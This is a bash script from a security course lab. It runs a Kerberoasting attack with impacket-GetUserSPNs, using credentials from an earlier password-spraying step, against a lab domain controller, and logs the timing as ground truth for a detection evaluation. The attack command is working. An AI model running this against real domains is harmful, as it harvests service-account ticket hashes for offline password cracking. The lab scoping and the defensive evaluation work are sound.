#!/usr/bin/env bash
# CNC 411 lab - Kerberoasting (MITRE T1558.003). Run on the Kali VM only.
# Usage: bash kerberoast.sh RUN-2026-002
# Uses one account stolen by spray.sh to ask DC01 for a service ticket, and
# records the start and end time as ground truth for the evaluation.
set -euo pipefail

TARGET="192.168.88.10"      # hard-coded: DC01 is the only allowed target
DOMAIN="lab.local"
STOLEN_USER="omar.adel"     # synthetic account opened by the password spraying
RUN_ID="${1:-RUN-2026-002}"
OUT="$HOME/lab-runs"

if [[ ! "$RUN_ID" =~ ^RUN-[0-9]{4}-[0-9]{3}$ ]]; then
    echo "Run ID must look like RUN-2026-002" >&2
    exit 1
fi

# Refuse to run if the target would be reached through a router.
ROUTE="$(ip -4 route get "$TARGET")"
# Only two ways are allowed: directly, or through the lab firewall.
if [[ "$ROUTE" == *" via "* && "$ROUTE" != *" via 192.168.116.5 "* ]]; then
    echo "DC01 is not on this VM's local lab network. Stopping." >&2
    exit 1
fi
SOURCE_IP="$(sed -n 's/.* src \([0-9.]*\).*/\1/p' <<< "$ROUTE")"

# The fake password is read from spray.sh, so it is not written twice.
PASSWORD="$(sed -n "s/^PASSWORD='\([^']*\)'.*/\1/p" "$HOME/spray.sh")"
if [[ -z "$PASSWORD" ]]; then
    echo "Run spray.sh first." >&2
    exit 1
fi

mkdir -p "$OUT"
HASHES="$OUT/$RUN_ID.hashes"
rm -f "$HASHES"
START="$(date -u +%Y-%m-%dT%H:%M:%SZ)"
echo "[$RUN_ID] $SOURCE_IP -> $TARGET as $STOLEN_USER, started $START"

impacket-GetUserSPNs "$DOMAIN/$STOLEN_USER:$PASSWORD" -dc-ip "$TARGET" -request -outputfile "$HASHES"

END="$(date -u +%Y-%m-%dT%H:%M:%SZ)"
if [[ ! -s "$HASHES" ]]; then
    echo "No ticket was received, so this run is not recorded." >&2
    exit 1
fi
echo "Ticket received, encryption type $(cut -d'$' -f3 "$HASHES" | head -1) (23 = old RC4)."
TRUTH="$OUT/ground_truth.csv"
[[ -f "$TRUTH" ]] || echo "exercise_run_id,mitre_technique_id,source_ip,target,start_utc,end_utc" > "$TRUTH"
echo "$RUN_ID,T1558.003,$SOURCE_IP,$TARGET,$START,$END" >> "$TRUTH"
echo "[$RUN_ID] finished $END. Ground truth saved in $TRUTH"
